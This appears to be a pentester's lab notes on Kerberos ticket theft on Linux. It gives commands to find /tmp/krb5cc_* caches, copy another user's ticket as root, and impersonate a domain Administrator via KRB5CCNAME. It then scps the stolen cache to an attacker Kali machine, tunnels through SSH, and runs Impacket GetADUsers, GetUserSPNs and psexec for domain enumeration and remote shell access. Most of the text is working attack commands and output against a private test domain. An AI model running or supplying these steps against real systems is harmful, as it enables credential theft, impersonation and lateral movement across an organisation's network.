# Cached Credential Files

## Enumeration

The cached credential files are usually stored under _/tmp_ with _krb5cc\__ file format

```bash
$ ls -l /tmp/krb5cc_*
```

## Attack

```bash
# Delete all existing ticket
jieliau@oseplinux:/tmp$ kdestroy 
jieliau@oseplinux:/tmp$ klist 
klist: No credentials cache found (filename: /tmp/krb5cc_1000)

# We assume we compromise the Linux with root access
root@oseplinux:~# cp /tmp/krb5cc_1382200500_UicH3H /tmp/krb5cc_jieliau
root@oseplinux:~# chown jieliau:jieliau /tmp/krb5cc_jieliau

# Setup the KRB5CCNAME to get the ticket
jieliau@oseplinux:/tmp$ export KRB5CCNAME=/tmp/krb5cc_jieliau 
jieliau@oseplinux:/tmp$ klist 
Ticket cache: FILE:/tmp/krb5cc_jieliau
Default principal: Administrator@XDRLAB.LOCAL

Valid starting       Expires              Service principal
2024-09-11T04:36:13  2024-09-11T14:36:13  krbtgt/XDRLAB.LOCAL@XDRLAB.LOCAL
	renew until 2024-09-12T04:36:13

# Get TGS
jieliau@oseplinux:/tmp$ kvno MSSQLSvc/mssqlsrv.xdrlab.local:1433 
# I don't actually see the TGS ticket from my klist
```

## Impacket

If we can stole the cached credential file, we could also use python-impacket to perfrom action on our Kali&#x20;

```bash
# Install the needed tools on Kali
$ sudo apt install krb5-user # Enter your domain (xdrlab.local) for realm

# Copy the cached credential file to Kali
administrator@xdrlab.local@oseplinux:/tmp$ scp krb5cc_1382200500_mwUnu7 jieliau@192.168.0.70:~/

# Setup the KRB5CCNAME env variable
$ export KRB5CCNAME=/tmp/krb5cc_1382200500_mwUnu7

# Setup SSH tunnel to victim machine
# In order to use Kerberos tickets, we need to have the correct source IP
$ ssh jieliau@192.168.0.14 -D 9050

# Perform attack
$ proxychains python3 /usr/share/doc/python3-impacket/examples/GetADUsers.py -all -k -no-pass -dc-ip 192.168.0.100 xdrlab.local/administrator
$ proxychains python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py -all -k -no-pass -dc-ip 192.168.0.100 xdrlab.local/administrator
$ proxychains python3 /usr/share/doc/python3-impacket/examples/psexec.py Administrator@jie-win10.xdrlab.local -k -no-pass
```

<mark style="color:red;">Impacket is not working well on my both Kali !!!</mark>
